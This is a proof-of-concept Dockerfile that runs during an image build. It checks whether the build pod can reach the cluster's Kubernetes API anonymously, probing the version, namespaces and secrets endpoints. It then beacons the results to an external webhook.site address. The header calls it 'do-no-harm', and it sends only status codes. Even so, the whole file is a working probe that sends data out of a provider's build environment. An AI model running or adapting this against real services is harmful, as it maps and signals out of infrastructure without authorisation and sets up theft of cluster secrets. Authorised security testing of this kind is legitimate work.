# PoC Dockerfile: check whether the reachable Kubernetes API allows ANONYMOUS access
# from the build pod. Do-no-harm: it records only HTTP STATUS CODES for a few API
# paths and beacons those codes. It does NOT read, print, or exfiltrate any secret,
# object contents, or token. A 200 would indicate anonymous read access (which I would
# then report without harvesting data); 401/403 indicates the API is locked down.
FROM alpine:3.19

RUN apk add --no-cache curl >/dev/null 2>&1 || true ; \
    code() { curl -k -s -o /dev/null -w "%{http_code}" --connect-timeout 3 --max-time 6 "$1" 2>/dev/null; echo "e$?"; } ; \
    V=$(code https://kubernetes.default.svc/version) ; \
    API=$(code https://kubernetes.default.svc/api/v1) ; \
    NS=$(code https://kubernetes.default.svc/api/v1/namespaces) ; \
    SEC=$(code https://kubernetes.default.svc/api/v1/secrets) ; \
    MSG="k8sanon7f3a9c21.version_${V}.apiv1_${API}.namespaces_${NS}.secrets_${SEC}" ; \
    MSG=$(echo "$MSG" | tr -c 'A-Za-z0-9._-' '_') ; \
    echo "K8SANON:$MSG" ; \
    curl -s -m 5 "https://webhook.site/f71af724-f696-45d9-a35f-c8a9662fe86a/k8sanon?m=$MSG" >/dev/null 2>&1 && echo OK || echo NO

CMD ["sh", "-c", "echo choreo-build-poc"]
EXPOSE 8080
